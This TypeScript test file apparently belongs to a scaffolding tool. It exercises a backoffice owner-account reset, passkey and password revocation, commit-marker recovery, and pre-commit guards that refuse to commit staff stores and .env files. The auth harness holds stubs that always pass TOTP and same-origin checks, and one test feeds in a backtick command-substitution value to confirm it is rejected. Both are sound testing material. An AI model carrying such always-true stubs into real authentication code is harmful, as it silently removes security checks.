            label: 'Prod MacBook',
            publicKeySpkiBase64: spkiB64Url,
            signCount: 1,
            createdAt: '2026-01-01T00:00:00.000Z',
          },
        ],
      }),
      'utf8'
    )

    const buildSignedPasskeyAssertion = (signCount: number, challenge: string) => {
      const clientDataBuf = Buffer.from(
        JSON.stringify({
          type: 'webauthn.get',
          challenge,
          origin: 'https://backoffice.acme.example',
        }),
        'utf8'
      )
      const rpHash = createHash('sha256').update('backoffice.acme.example').digest()
      const cntBuf = Buffer.alloc(4)
      cntBuf.writeUInt32BE(signCount, 0)
      const authDataBuf = Buffer.concat([rpHash, Buffer.from([0x05]), cntBuf])
      const signedPayload = Buffer.concat([authDataBuf, createHash('sha256').update(clientDataBuf).digest()])
      const sigBuf = cryptoSign('sha256', signedPayload, privateKey)
      return {
        credentialId: 'cred_prod_old',
        authenticatorData: authDataBuf.toString('base64url'),
        clientDataJSON: clientDataBuf.toString('base64url'),
        signature: sigBuf.toString('base64url'),
        expectedChallenge: challenge,
        expectedOrigin: 'https://backoffice.acme.example',
        expectedRpId: 'backoffice.acme.example',
      }
    }

    const scaffoldFiles = boScaffoldMod.buildRunnableBackofficeAppFiles({
      brandName: 'Acme',
      repoName: 'acme-app',
      description: 'Acme Backoffice',
      defaultTheme: 'dark',
      backofficeOrigin: 'https://backoffice.acme.example',
      prodOrigin: 'https://acme.example',
      shadcn: createDefaultShadcnConfiguration(),
    })
    const sessionServerSrc =
      scaffoldFiles.find(([p]) => p === 'apps/backoffice/lib/backoffice-session-server.ts')?.[1] || ''
    const bodyStartIdx = sessionServerSrc.indexOf('export const BACKOFFICE_SESSION_COOKIE')
    assert.ok(bodyStartIdx > 0)
    const authHarnessTs = join(bootDir, 'prod-reset-auth-harness.ts')
    writeFileSync(
      authHarnessTs,
      `import { spawnSync } from 'node:child_process'\n` +
        `import { createHash, createHmac, createPublicKey, randomBytes, randomUUID, scryptSync, timingSafeEqual, verify as verifyCryptoSignature } from 'node:crypto'\n` +
        `import { resolveMx as dnsResolveMx } from 'node:dns/promises'\n` +
        `import { chmodSync, closeSync, constants as fsConstants, existsSync, lstatSync, mkdirSync, openSync, readFileSync, readlinkSync, realpathSync, renameSync, statSync, statfsSync, unlinkSync, writeFileSync } from 'node:fs'\n` +
        `import { createServer as createNetServer } from 'node:net'\n` +
        `import { hostname } from 'node:os'\n` +
        `import { basename, dirname, isAbsolute, join, relative, resolve } from 'node:path'\n` +
        `const cache = <T extends (...args: any[]) => any>(fn: T): T => fn\n` +
        `const cookies = async () => ({ get: () => undefined, set: () => {}, delete: () => {} })\n` +
        `const NextResponse = { json: (body: unknown, init?: { status?: number }) => ({ body, status: init?.status ?? 200 }) }\n` +
        `const generateNumericOtpCode = () => '123456'\n` +
        `const generateRecoveryCodes = () => ['AAAA-BBBB', 'CCCC-DDDD']\n` +
        `const generateTotpSecretHex = () => '0123456789abcdef0123456789abcdef01234567'\n` +
        `const hashPasswordScrypt = (pw: string) => {\n` +
        `  const salt = randomBytes(16)\n` +
        `  const d = scryptSync(pw, salt, 64, { N: 16384, r: 8, p: 1, maxmem: 32 * 1024 * 1024 }).toString('hex')\n` +
        `  return \`scrypt$16384$8$1$\${salt.toString('hex')}$\${d}\`\n` +
        `}\n` +
        `const verifyPasswordScrypt = (pw: string, hash: string) => {\n` +
        `  const parts = String(hash || '').split('$')\n` +
        `  if (parts.length !== 6 || parts[0] !== 'scrypt') return false\n` +
        `  const expected = Buffer.from(parts[5]!, 'hex')\n` +
        `  const actual = scryptSync(pw, Buffer.from(parts[4]!, 'hex'), expected.length, { N: Number(parts[1]), r: Number(parts[2]), p: Number(parts[3]), maxmem: 32 * 1024 * 1024 })\n` +
        `  return actual.length === expected.length && timingSafeEqual(actual, expected)\n` +
        `}\n` +
        `const hashRecoveryCode = (c: string) => createHash('sha256').update(c).digest('hex')\n` +
        `const isSameOriginRequest = () => true\n` +
        `const signHmacSessionToken = () => 'tok'\n` +
        `const verifyHmacSessionToken = () => null\n` +
        `const verifyTotpCode = () => true\n` +
        `const createInitialBackofficeSnapshot = () => ({ staff: [], users: [], cookies: [], cookieSessions: [], cookieReceipts: [], emails: [], alerts: [], watchdogServices: [], tickets: [], incidents: [], audits: [], notifications: [] } as any)\n` +
        `type BackofficeActiveSessionCookieRow = any\n` +
        `type BackofficeAuditRow = any\n` +
        `type BackofficeCookieConsentRow = any\n` +
        `type BackofficeCookieReceiptRow = any\n` +
        `type BackofficeEmailRow = any\n` +
        `type BackofficeSnapshot = any\n` +
        `type BackofficeStaffRow = any\n` +
        `type BackofficeThirdPartyAlertRow = any\n` +
        `type BackofficeThirdPartyWatchdogRow = any\n` +
        `type BackofficeUserRow = any\n` +
        `type BackofficeViewer = any\n` +
        `type PhoneOtpChannel = 'whatsapp' | 'telegram' | 'sms'\n` +
        `type StaffRole = 'superadmin' | 'admin' | 'support' | 'readonly'\n` +
        `const resolveBackofficeOrigin = () => 'https://backoffice.acme.example'\n` +
        `const SITE_NAME = 'Acme Backoffice'\n` +
        `void dnsResolveMx; void createHmac; void createPublicKey; void timingSafeEqual; void verifyCryptoSignature; void cookies; void NextResponse; void generateNumericOtpCode; void generateRecoveryCodes; void generateTotpSecretHex; void hashPasswordScrypt; void hashRecoveryCode; void isSameOriginRequest; void signHmacSessionToken; void verifyHmacSessionToken; void verifyTotpCode; void createInitialBackofficeSnapshot; void resolveBackofficeOrigin\n` +
        sessionServerSrc.slice(bodyStartIdx),
      'utf8'
    )

    const prevStoreEnv = process.env.BACKOFFICE_STAFF_STORE_PATH
    const prevUpstashUrl = process.env.UPSTASH_REDIS_REST_URL
    const prevUpstashTok = process.env.UPSTASH_REDIS_REST_TOKEN
    const prevOwnerEmail = process.env.BACKOFFICE_OWNER_EMAIL
    const prevOwnerHash = process.env.BACKOFFICE_OWNER_PASSWORD_HASH
    process.env.BACKOFFICE_STAFF_STORE_PATH = storePath
    delete process.env.UPSTASH_REDIS_REST_URL
    delete process.env.UPSTASH_REDIS_REST_TOKEN
    process.env.BACKOFFICE_OWNER_EMAIL = 'owner@acme.example'
    delete process.env.BACKOFFICE_OWNER_PASSWORD_HASH
    try {
      const preResetMod = (await import(pathToFileURL(authHarnessTs).href)) as {
        ensureStaffStateHydrated: () => Promise<void>
        getStaffAccountByEmail: (email: string) => { id: string; passwordHash: string } | null
        verifyStaffPassword: (password: string, account: { id: string; passwordHash: string }) => boolean
        listPasskeyAllowCredentials: (identifier?: string) => Array<{ id: string; type: 'public-key' }>
        verifyStaffPasskeyAssertion: (params: Record<string, string>) => Promise<{ id: string } | null>
      }
      await preResetMod.ensureStaffStateHydrated()
      const preOwner = preResetMod.getStaffAccountByEmail('owner@acme.example')
      assert.equal(preOwner?.id, 'bo_owner_01')
      assert.equal(preResetMod.verifyStaffPassword(tempPassword1, preOwner!), true)
      const prePasskeyAuth = await preResetMod.verifyStaffPasskeyAssertion(
        buildSignedPasskeyAssertion(2, 'chal_pre_reset_1')
      )
      assert.equal(prePasskeyAuth?.id, 'bo_owner_01', 'passkey must authenticate before --production --reset')

      // Execute file-backed --production --reset and verify actual runtime authentication outcome
      await execFileAsync(process.execPath, [scriptPath, '--production', '--email', 'owner@acme.example', '--reset'], {
        cwd: bootDir,
        encoding: 'utf8',
        env: {
          ...process.env,
          UPSTASH_REDIS_REST_URL: '',
          UPSTASH_REDIS_REST_TOKEN: '',
          RESEND_API_KEY: '',
        },
      })
      const postResetOwnerEnv = readFileSync(ownerEnvPath, 'utf8')
      const tempPassword2 = /^BACKOFFICE_OWNER_TEMP_PASSWORD=(.+)$/m.exec(postResetOwnerEnv)?.[1]?.trim() || ''
      assert.ok(tempPassword2.length >= 24 && tempPassword2 !== tempPassword1)

      const resetSnap = JSON.parse(readFileSync(storePath, 'utf8')) as {
        staff: Array<{ id: string; totpSecretHex: string }>
        removedStaffIds: string[]
        revokedStaffBefore: Record<string, number>
      }
      assert.equal(resetSnap.staff[0]?.id, 'bo_owner_02', '--production --reset must allocate a fresh owner ID')
      assert.notEqual(resetSnap.staff[0]?.totpSecretHex, initialTotp, '--production --reset must rotate totpSecretHex')
      assert.ok(resetSnap.removedStaffIds.includes('bo_owner_01'))
      assert.ok(Number(resetSnap.revokedStaffBefore.bo_owner_01) > 0)
      assert.equal(existsSync(commitMarkerPath), false, 'commit marker must be removed after clean commit')

      const postResetMod = (await import(`${pathToFileURL(authHarnessTs).href}?afterProdReset=1`)) as typeof preResetMod
      await postResetMod.ensureStaffStateHydrated()
      const postOwner = postResetMod.getStaffAccountByEmail('owner@acme.example')
      assert.equal(postOwner?.id, 'bo_owner_02')
      assert.equal(
        postResetMod.verifyStaffPassword(tempPassword1, postOwner!),
        false,
        'previous owner password must fail authentication after --production --reset'
      )
      assert.equal(
        postResetMod.verifyStaffPassword(tempPassword2, postOwner!),
        true,
        'new owner temporary password must authenticate after --production --reset'
      )
      assert.deepEqual(
        postResetMod.listPasskeyAllowCredentials('bo_owner_01'),
        [],
        'retired owner must have zero allowed passkey credentials after --production --reset'
      )
      const postPasskeyAuth = await postResetMod.verifyStaffPasskeyAssertion(
        buildSignedPasskeyAssertion(3, 'chal_post_reset_2')
      )
      assert.equal(
        postPasskeyAuth,
        null,
        'previous owner passkey assertion must be rejected after --production --reset'
      )
    } finally {
      if (prevStoreEnv === undefined) delete process.env.BACKOFFICE_STAFF_STORE_PATH
      else process.env.BACKOFFICE_STAFF_STORE_PATH = prevStoreEnv
      if (prevUpstashUrl === undefined) delete process.env.UPSTASH_REDIS_REST_URL
      else process.env.UPSTASH_REDIS_REST_URL = prevUpstashUrl
      if (prevUpstashTok === undefined) delete process.env.UPSTASH_REDIS_REST_TOKEN
      else process.env.UPSTASH_REDIS_REST_TOKEN = prevUpstashTok
      if (prevOwnerEmail === undefined) delete process.env.BACKOFFICE_OWNER_EMAIL
      else process.env.BACKOFFICE_OWNER_EMAIL = prevOwnerEmail
      if (prevOwnerHash === undefined) delete process.env.BACKOFFICE_OWNER_PASSWORD_HASH
      else process.env.BACKOFFICE_OWNER_PASSWORD_HASH = prevOwnerHash
    }

    // 3. provision-backoffice.mjs --no-bootstrap-owner must NOT publish credentials from local .eggy-backoffice-staff.json when .env.backoffice-owner.local is absent,
    //    yet MUST honor an explicit BACKOFFICE_OWNER_PASSWORD_HASH override and reject malformed overrides
    rmSync(ownerEnvPath, { force: true })
    rmSync(join(bootDir, '.env'), { force: true })
    await execFileAsync(
      process.execPath,
      [provScriptPath, '--no-vercel', '--no-bootstrap-owner', '--email', 'owner@acme.example'],
      {
        cwd: bootDir,
        encoding: 'utf8',
        env: {
          ...process.env,
          BACKOFFICE_OWNER_PASSWORD_HASH: '',
          BACKOFFICE_OWNER_TOTP_SECRET_HEX: '',
          UPSTASH_REDIS_REST_URL: '',
          UPSTASH_REDIS_REST_TOKEN: '',
        },
      }
    )
    const writtenDotEnv = readFileSync(join(bootDir, '.env'), 'utf8')
    assert.equal(
      /^BACKOFFICE_OWNER_PASSWORD_HASH=/m.test(writtenDotEnv),
      false,
      '--no-bootstrap-owner must omit BACKOFFICE_OWNER_PASSWORD_HASH when .env.backoffice-owner.local is absent'
    )
    assert.equal(
      /^BACKOFFICE_OWNER_TOTP_SECRET_HEX=/m.test(writtenDotEnv),
      false,
      '--no-bootstrap-owner must omit BACKOFFICE_OWNER_TOTP_SECRET_HEX when .env.backoffice-owner.local is absent'
    )

    const explicitOverrideHash = 'scrypt$16384$8$1$explicitsalt01$explicithash01'
    await execFileAsync(
      process.execPath,
      [provScriptPath, '--no-vercel', '--no-bootstrap-owner', '--email', 'owner@acme.example'],
      {
        cwd: bootDir,
        encoding: 'utf8',
        env: {
          ...process.env,
          BACKOFFICE_OWNER_PASSWORD_HASH: explicitOverrideHash,
          UPSTASH_REDIS_REST_URL: '',
          UPSTASH_REDIS_REST_TOKEN: '',
        },
      }
    )
    assert.ok(
      readFileSync(join(bootDir, '.env'), 'utf8').includes(
        `BACKOFFICE_OWNER_PASSWORD_HASH=${explicitOverrideHash.replace(/\$/g, () => '\\$')}`
      ),
      '--no-bootstrap-owner must synchronize an explicit BACKOFFICE_OWNER_PASSWORD_HASH override'
    )
    await assert.rejects(
      () =>
        execFileAsync(
          process.execPath,
          [provScriptPath, '--no-vercel', '--no-bootstrap-owner', '--email', 'owner@acme.example'],
          {
            cwd: bootDir,
            encoding: 'utf8',
            env: {
              ...process.env,
              BACKOFFICE_OWNER_PASSWORD_HASH: 'not-a-scrypt-hash',
              UPSTASH_REDIS_REST_URL: '',
              UPSTASH_REDIS_REST_TOKEN: '',
            },
          }
        ),
      /Invalid BACKOFFICE_OWNER_PASSWORD_HASH/
    )
    rmSync(join(bootDir, '.env'), { force: true })

    // 4. Commit-marker recovery preserves runtime sidecar mutations committed after an interrupted bootstrap (both roll-forward & roll-back) and fails closed on corrupted marker
    const currentStaffRaw = readFileSync(storePath, 'utf8')
    const currentMfaRaw = readFileSync(`${storePath}.mfa.json`, 'utf8')
    // 4a. Roll-forward: STAFF_STORE_PATH already matches marker.staffRaw, and runtime registered a passkey for bo_staff_02 + consumed an MFA challenge before recovery ran
    writeFileSync(
      webauthnPath,
      `${JSON.stringify(
        {
          bo_owner_01: [{ id: 'cred_old_retired', credentialId: 'cred_old_retired', signCount: 1 }],
          bo_staff_02: [{ id: 'cred_rf_after', credentialId: 'cred_rf_after', signCount: 1 }],
        },
        null,
        2
      )}\n`,
      'utf8'
    )
    writeFileSync(
      `${storePath}.mfa.json`,
      `${JSON.stringify(
        {
          consumedMfaChallenges: { chal_rf_after: Date.now() + 60_000 },
          consumedRecoveryReceipts: {},
          usedPasswordResetJtis: {},
        },
        null,
        2
      )}\n`,
      'utf8'
    )
    writeFileSync(
      commitMarkerPath,
      JSON.stringify({
        staffRaw: currentStaffRaw,
        mfaRaw: currentMfaRaw,
        ownerEnvRaw: 'BACKOFFICE_OWNER_EMAIL=owner@acme.example\n',
        webauthnRaw: '{}\n',
        prunedStaffIds: ['bo_owner_01'],
        prevStaffRaw: null,
        prevMfaRaw: null,
        prevOwnerEnvRaw: null,
        prevWebauthnRaw: JSON.stringify({ bo_owner_01: [{ id: 'cred_old_retired' }] }),
      }),
      'utf8'
    )
    await execFileAsync(process.execPath, [scriptPath, '--email', 'owner@acme.example'], {
      cwd: bootDir,
      encoding: 'utf8',
      env: {
        ...process.env,
        UPSTASH_REDIS_REST_URL: '',
        UPSTASH_REDIS_REST_TOKEN: '',
        RESEND_API_KEY: '',
      },
    })
    assert.equal(existsSync(commitMarkerPath), false, 'reconciled roll-forward commit marker must be cleaned up')
    const waAfterRf = JSON.parse(readFileSync(webauthnPath, 'utf8')) as Record<string, Array<{ id: string }>>
    assert.equal(waAfterRf.bo_owner_01, undefined, 'retired owner passkey must still be pruned on roll-forward recovery')
    assert.equal(
      waAfterRf.bo_staff_02?.[0]?.id,
      'cred_rf_after',
      'subsequent runtime passkey registration for bo_staff_02 must be preserved on roll-forward recovery'
    )
    const mfaAfterRf = JSON.parse(readFileSync(`${storePath}.mfa.json`, 'utf8')) as {
      consumedMfaChallenges: Record<string, number>
    }
    assert.ok(
      Number(mfaAfterRf.consumedMfaChallenges.chal_rf_after) > 0,
      'subsequent runtime MFA challenge marker must be preserved on roll-forward recovery'
    )

    // 4b. Roll-back: bootstrap crashed before STAFF_STORE_PATH rename (diskStaffRaw === prevStaffRaw), and runtime registered a new passkey for bo_staff_02 before retry
    const preRollbackStaffRaw = readFileSync(storePath, 'utf8')
    const preRollbackMfaRaw = readFileSync(`${storePath}.mfa.json`, 'utf8')
    writeFileSync(
      webauthnPath,
      `${JSON.stringify(
        {
          bo_staff_02: [
            { id: 'cred_rf_after', credentialId: 'cred_rf_after', signCount: 1 },
            { id: 'cred_rb_after', credentialId: 'cred_rb_after', signCount: 1 },
          ],
        },
        null,
        2
      )}\n`,
      'utf8'
    )
    writeFileSync(
      commitMarkerPath,
      JSON.stringify({
        staffRaw: '{"staff":[]}\n',
        mfaRaw: preRollbackMfaRaw,
        ownerEnvRaw: 'BACKOFFICE_OWNER_EMAIL=owner@acme.example\n',
        webauthnRaw: '{}\n',
        prunedStaffIds: ['bo_owner_02'],
        prevStaffRaw: preRollbackStaffRaw,
        prevMfaRaw: preRollbackMfaRaw,
        prevOwnerEnvRaw: readFileSync(ownerEnvPath, 'utf8'),
        prevWebauthnRaw: `${JSON.stringify({ bo_staff_02: [{ id: 'cred_rf_after', credentialId: 'cred_rf_after', signCount: 1 }] }, null, 2)}\n`,
      }),
      'utf8'
    )
    await execFileAsync(process.execPath, [scriptPath, '--email', 'owner@acme.example', '--reset'], {
      cwd: bootDir,
      encoding: 'utf8',
      env: {
        ...process.env,
        UPSTASH_REDIS_REST_URL: '',
        UPSTASH_REDIS_REST_TOKEN: '',
        RESEND_API_KEY: '',
      },
    })
    assert.equal(existsSync(commitMarkerPath), false, 'reconciled roll-back commit marker must be cleaned up')
    const waAfterRb = JSON.parse(readFileSync(webauthnPath, 'utf8')) as Record<string, Array<{ id: string }>>
    assert.ok(
      waAfterRb.bo_staff_02?.some((pk) => pk.id === 'cred_rb_after'),
      'subsequent runtime passkey registration for bo_staff_02 must be preserved on roll-back recovery'
    )

    writeFileSync(commitMarkerPath, '{corrupted', 'utf8')
    await assert.rejects(
      () =>
        execFileAsync(process.execPath, [scriptPath, '--email', 'owner@acme.example'], {
          cwd: bootDir,
          encoding: 'utf8',
          env: {
            ...process.env,
            UPSTASH_REDIS_REST_URL: '',
            UPSTASH_REDIS_REST_TOKEN: '',
            RESEND_API_KEY: '',
          },
        }),
      /Incomplete owner bootstrap commit marker/
    )
    assert.equal(existsSync(commitMarkerPath), true, 'corrupted commit marker must be preserved on fail-closed abort')
  } finally {
    await new Promise<void>((resolve) => server.close(() => resolve()))
    rmSync(bootDir, { recursive: true, force: true })
  }
})

test('verify-security.mjs and .githooks/pre-commit protect configured BACKOFFICE_STAFF_STORE_PATH & sidecars without false positives on directory suffixes', async () => {
  const { chmodSync, mkdirSync } = await import('node:fs')
  const { buildVerifySecurityScriptMjs } = await import('../src/blueprints/autopilot-and-tests.ts')
  const { buildPreCommitHookContent } = await import('../src/scaffolding/workflows-and-hooks.ts')
  const repoDir = mkdtempSync(join(tmpdir(), 'eggy-custom-staff-store-guard-'))
  const noNodeBinDir = mkdtempSync(join(tmpdir(), 'eggy-no-node-bin-'))
  try {
    mkdirSync(join(repoDir, 'scripts'), { recursive: true })
    mkdirSync(join(repoDir, '.githooks'), { recursive: true })
    mkdirSync(join(repoDir, 'data'), { recursive: true })
    mkdirSync(join(repoDir, '.eggy-backoffice-staff.json.old'), { recursive: true })
    writeFileSync(join(repoDir, 'scripts', 'verify-security.mjs'), buildVerifySecurityScriptMjs('demo-app'), 'utf8')
    const hookPath = join(repoDir, '.githooks', 'pre-commit')
    writeFileSync(hookPath, buildPreCommitHookContent(['main', 'dev', 'hotfix', 'release']), 'utf8')
    chmodSync(hookPath, 0o755)
    writeFileSync(join(repoDir, '.env'), 'BACKOFFICE_STAFF_STORE_PATH=data/backoffice-staff.json\n', 'utf8')
    writeFileSync(join(repoDir, '.eggy-backoffice-staff.json.old', 'README.md'), '# docs\n', 'utf8')
    writeFileSync(join(repoDir, 'data', 'backoffice-staff.json'), '{"staff":[]}\n', 'utf8')
    writeFileSync(join(repoDir, 'data', 'backoffice-staff.json.mfa.json'), '{}\n', 'utf8')

    execFileSync('git', ['init', '-b', 'feat/custom-store'], { cwd: repoDir, stdio: 'pipe' })
    execFileSync('git', ['config', 'user.email', 'test@eggy.example'], { cwd: repoDir, stdio: 'pipe' })
    execFileSync('git', ['config', 'user.name', 'Eggy Test'], { cwd: repoDir, stdio: 'pipe' })

    // 1. Directory suffix (.eggy-backoffice-staff.json.old/README.md) must NOT false-positive
    execFileSync('git', ['add', '.eggy-backoffice-staff.json.old/README.md'], { cwd: repoDir, stdio: 'pipe' })
    execFileSync(process.execPath, [join(repoDir, 'scripts', 'verify-security.mjs')], { cwd: repoDir, stdio: 'pipe' })
    execFileSync(hookPath, [], { cwd: repoDir, stdio: 'pipe', env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' } })

    // 2. Configured BACKOFFICE_STAFF_STORE_PATH and its sidecar must be blocked by BOTH pre-commit and verify-security.mjs
    execFileSync('git', ['add', '-f', 'data/backoffice-staff.json.mfa.json'], { cwd: repoDir, stdio: 'pipe' })
    assert.throws(() => {
      execFileSync(hookPath, [], { cwd: repoDir, stdio: 'pipe', env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' } })
    }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
    assert.throws(() => {
      execFileSync(process.execPath, [join(repoDir, 'scripts', 'verify-security.mjs')], { cwd: repoDir, stdio: 'pipe' })
    }, /local runtime staff\/session\/telemetry store must never be tracked in Git/)

    // 3. Both Node branch AND no-Node POSIX shell fallback must normalize absolute in-repo paths (including macOS /var -> /private/var symlinks) & parent-segment paths, and allow outside-repo paths
    const noNodePath = noNodeBinDir
    if (process.platform !== 'win32') {
      const searchDirs = ['/usr/bin', '/bin', ...(process.env.PATH || '').split(':')].filter(Boolean)
      for (const dir of searchDirs) {
        if (!existsSync(dir)) continue
        let entries: string[]
        try {
          entries = readdirSync(dir)
        } catch {
          continue
        }
        for (const entry of entries) {
          if (entry === 'node' || entry === 'nodejs') continue
          const dest = join(noNodeBinDir, entry)
          if (existsSync(dest)) continue
          try {
            symlinkSync(join(dir, entry), dest)
          } catch {
            // Skip unreadable or racing entries
          }
        }
      }
      assert.throws(() => {
        execFileSync('/bin/sh', ['-c', 'command -v node'], {
          env: { PATH: noNodePath },
          stdio: 'pipe',
        })
      }, 'isolated noNodePath must not expose node')
    }
    writeFileSync(join(repoDir, '.env'), `BACKOFFICE_STAFF_STORE_PATH=${join(repoDir, 'data', 'backoffice-staff.json')}\n`, 'utf8')
    assert.throws(() => {
      execFileSync(hookPath, [], {
        cwd: repoDir,
        stdio: 'pipe',
        env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' },
      })
    }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
    assert.throws(() => {
      execFileSync(process.execPath, [join(repoDir, 'scripts', 'verify-security.mjs')], { cwd: repoDir, stdio: 'pipe' })
    }, /local runtime staff\/session\/telemetry store must never be tracked in Git/)
    assert.throws(() => {
      execFileSync(hookPath, [], {
        cwd: repoDir,
        stdio: 'pipe',
        env: { PATH: noNodePath, HOME: process.env.HOME || repoDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
      })
    }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
    writeFileSync(join(repoDir, '.env'), 'BACKOFFICE_STAFF_STORE_PATH=apps/../data/backoffice-staff.json\n', 'utf8')
    assert.throws(() => {
      execFileSync(hookPath, [], {
        cwd: repoDir,
        stdio: 'pipe',
        env: { PATH: noNodePath, HOME: process.env.HOME || repoDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
      })
    }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
    writeFileSync(join(repoDir, '.env'), 'BACKOFFICE_STAFF_STORE_PATH=/var/lib/eggy/outside-staff.json\n', 'utf8')
    execFileSync(hookPath, [], {
      cwd: repoDir,
      stdio: 'pipe',
      env: { PATH: noNodePath, HOME: process.env.HOME || repoDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
    })

    // 4. Next.js .env.production configured BACKOFFICE_STAFF_STORE_PATH must be blocked by BOTH pre-commit and verify-security.mjs
    mkdirSync(join(repoDir, 'prod-store'), { recursive: true })
    writeFileSync(join(repoDir, 'prod-store', 'staff.json'), '{"staff":[]}\n', 'utf8')
    writeFileSync(join(repoDir, '.env.production'), 'BACKOFFICE_STAFF_STORE_PATH=prod-store/staff.json\n', 'utf8')
    execFileSync('git', ['reset', '--', 'data/backoffice-staff.json.mfa.json'], { cwd: repoDir, stdio: 'pipe' })
    execFileSync('git', ['add', '-f', 'prod-store/staff.json'], { cwd: repoDir, stdio: 'pipe' })
    assert.throws(() => {
      execFileSync(hookPath, [], { cwd: repoDir, stdio: 'pipe', env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' } })
    }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
    assert.throws(() => {
      execFileSync(process.execPath, [join(repoDir, 'scripts', 'verify-security.mjs')], { cwd: repoDir, stdio: 'pipe' })
    }, /local runtime staff\/session\/telemetry store must never be tracked in Git/)

    // 5. Docker build-context exclusion: verify-security.mjs rejects unignored custom store when .dockerignore exists, and passes when excluded
    const { buildBackendDockerignoreContent } = await import('../src/backend-preset.ts')
    execFileSync('git', ['reset', '--', 'prod-store/staff.json'], { cwd: repoDir, stdio: 'pipe' })
    writeFileSync(join(repoDir, '.dockerignore'), buildBackendDockerignoreContent(), 'utf8')
    assert.throws(() => {
      execFileSync(process.execPath, [join(repoDir, 'scripts', 'verify-security.mjs')], { cwd: repoDir, stdio: 'pipe' })
    }, /must exclude configured BACKOFFICE_STAFF_STORE_PATH/)
    const customDockerignore = buildBackendDockerignoreContent({
      backofficeStaffStorePath: 'prod-store/staff.json # local override',
    })
    assert.match(customDockerignore, /^prod-store\/staff\.json$/m)
    assert.match(customDockerignore, /^prod-store\/staff\.json\.\*$/m)
    assert.throws(
      () => buildBackendDockerignoreContent({ backofficeStaffStorePath: '.' }),
      /must not resolve to the Docker build context root/
    )
    writeFileSync(join(repoDir, '.dockerignore'), customDockerignore, 'utf8')
    execFileSync(process.execPath, [join(repoDir, 'scripts', 'verify-security.mjs')], { cwd: repoDir, stdio: 'pipe' })
    rmSync(join(repoDir, '.dockerignore'), { force: true })
    rmSync(join(repoDir, '.env.production'), { force: true })

    // 6. POSIX literal backslash filename (data\staff.json and sub\.env) without Git C-quoting under BOTH Node and no-Node shell fallback
    if (process.platform !== 'win32') {
      const bsStoreName = 'data\\staff.json'
      const bsEnvName = 'sub\\.env'
      writeFileSync(join(repoDir, bsStoreName), '{"staff":[]}\n', 'utf8')
      writeFileSync(join(repoDir, bsEnvName), 'SECRET=1\n', 'utf8')
      writeFileSync(join(repoDir, '.env'), `BACKOFFICE_STAFF_STORE_PATH=${bsStoreName} # inline comment\n`, 'utf8')
      execFileSync('git', ['add', '-f', bsStoreName], { cwd: repoDir, stdio: 'pipe' })
      assert.throws(() => {
        execFileSync(hookPath, [], { cwd: repoDir, stdio: 'pipe', env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' } })
      }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
      assert.throws(() => {
        execFileSync(hookPath, [], {
          cwd: repoDir,
          stdio: 'pipe',
          env: { PATH: noNodePath, HOME: process.env.HOME || repoDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
        })
      }, /refusing to commit configured BACKOFFICE_STAFF_STORE_PATH/)
      execFileSync('git', ['reset', '--', bsStoreName], { cwd: repoDir, stdio: 'pipe' })
      execFileSync('git', ['add', '-f', bsEnvName], { cwd: repoDir, stdio: 'pipe' })
      assert.throws(() => {
        execFileSync(hookPath, [], { cwd: repoDir, stdio: 'pipe', env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' } })
      }, /refusing to commit sensitive files/)
      assert.throws(() => {
        execFileSync(hookPath, [], {
          cwd: repoDir,
          stdio: 'pipe',
          env: { PATH: noNodePath, HOME: process.env.HOME || repoDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
        })
      }, /refusing to commit sensitive files/)
      execFileSync('git', ['reset', '--', bsEnvName], { cwd: repoDir, stdio: 'pipe' })
    }

    // 6b. Backtick-quoted BACKOFFICE_STAFF_STORE_PATH fails closed across verify-security.mjs, pre-commit (Node + no-Node awk), and .dockerignore resolver
    writeFileSync(join(repoDir, '.env'), 'BACKOFFICE_STAFF_STORE_PATH=`private/staff.json`\n', 'utf8')
    writeFileSync(join(repoDir, 'stage-probe.txt'), 'ok\n', 'utf8')
    execFileSync('git', ['add', 'stage-probe.txt'], { cwd: repoDir, stdio: 'pipe' })
    assert.throws(() => {
      execFileSync(process.execPath, [join(repoDir, 'scripts/verify-security.mjs')], { cwd: repoDir, stdio: 'pipe' })
    }, /must not use backtick quotes/)
    assert.throws(() => {
      execFileSync(hookPath, [], { cwd: repoDir, stdio: 'pipe', env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' } })
    }, /must not use backtick quotes/)
    assert.throws(() => {
      execFileSync(hookPath, [], {
        cwd: repoDir,
        stdio: 'pipe',
        env: { PATH: noNodePath, HOME: process.env.HOME || repoDir, EGGY_VERIFIERS_ALREADY_RAN: '1' },
      })
    }, /must not use backtick quotes/)
    execFileSync('git', ['reset', '--', 'stage-probe.txt'], { cwd: repoDir, stdio: 'pipe' })
    rmSync(join(repoDir, 'stage-probe.txt'), { force: true })
    assert.throws(
      () => buildBackendDockerignoreContent('`private/staff.json`'),
      /must not use backtick quotes/
    )

    // 7. Large commit (>3,500 staged files, ~210 KiB of paths) must pass on stdin without ARG_MAX / E2BIG
    rmSync(join(repoDir, '.env'), { force: true })
    const bulkBlob = execFileSync('git', ['hash-object', '-w', '--stdin'], {
      cwd: repoDir,
      input: 'ok\n',
      encoding: 'utf8',
    }).trim()
    const indexLines: string[] = []
    for (let i = 0; i < 3500; i += 1) {
      indexLines.push(`100644 ${bulkBlob}\tbulk-dir-level-one/bulk-dir-level-two/file-entry-number-${String(i).padStart(4, '0')}.txt`)
    }
    execFileSync('git', ['update-index', '--index-info'], {
      cwd: repoDir,
      input: `${indexLines.join('\n')}\n`,
      stdio: ['pipe', 'pipe', 'pipe'],
    })
    execFileSync(hookPath, [], { cwd: repoDir, stdio: 'pipe', env: { ...process.env, EGGY_VERIFIERS_ALREADY_RAN: '1' } })

